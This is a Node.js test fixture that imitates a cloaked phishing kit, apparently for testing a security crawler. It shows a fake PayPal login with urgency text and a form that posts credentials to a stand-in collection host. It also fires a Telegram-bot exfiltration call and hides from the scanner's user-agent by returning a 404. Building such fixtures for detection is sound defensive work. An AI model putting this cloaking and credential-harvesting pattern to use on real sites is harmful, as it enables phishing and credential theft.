// Local stand-in for a cloaked phishing kit, used by the end-to-end tests.
// Security crawlers get a 404; real browsers get a fake brand login that
// posts to another domain and reports to a Telegram bot.
import http from "node:http";

const PORT = Number(process.env.FIXTURE_PORT ?? 8796);

const LOGIN_PAGE = `<!doctype html><html><head><title>Sign in to your PayPal account</title></head><body>
<h1>PayPal</h1><p>Your account has been limited. Confirm your details within 24 hours to restore access.</p>
<form method="post" action="https://collect-gate.example/post.php">
<input name="email" type="email"><input name="password" type="password"><button>Log In</button></form>
<script>fetch("https://api.telegram.org/bot0000:demo/sendMessage", { method: "POST" })</script>
</body></html>`;

http
  .createServer((req, res) => {
    if (req.url === "/go") {
      res.writeHead(302, { location: "/account/verify" });
      return res.end();
    }
    if (req.url === "/blog") {
      res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      return res.end("<title>Gardening tips</title><article><h1>Spring planting</h1><p>Water seedlings every morning.</p></article>");
    }
    if ((req.headers["user-agent"] ?? "").includes("ThreatLens")) {
      res.writeHead(404, { "content-type": "text/html" });
      return res.end("<title>404 Not Found</title><h1>Not Found</h1>");
    }
    res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    res.end(LOGIN_PAGE);
  })
  .listen(PORT, "127.0.0.1", () => console.log(`fixture site on http://localhost:${PORT}`));
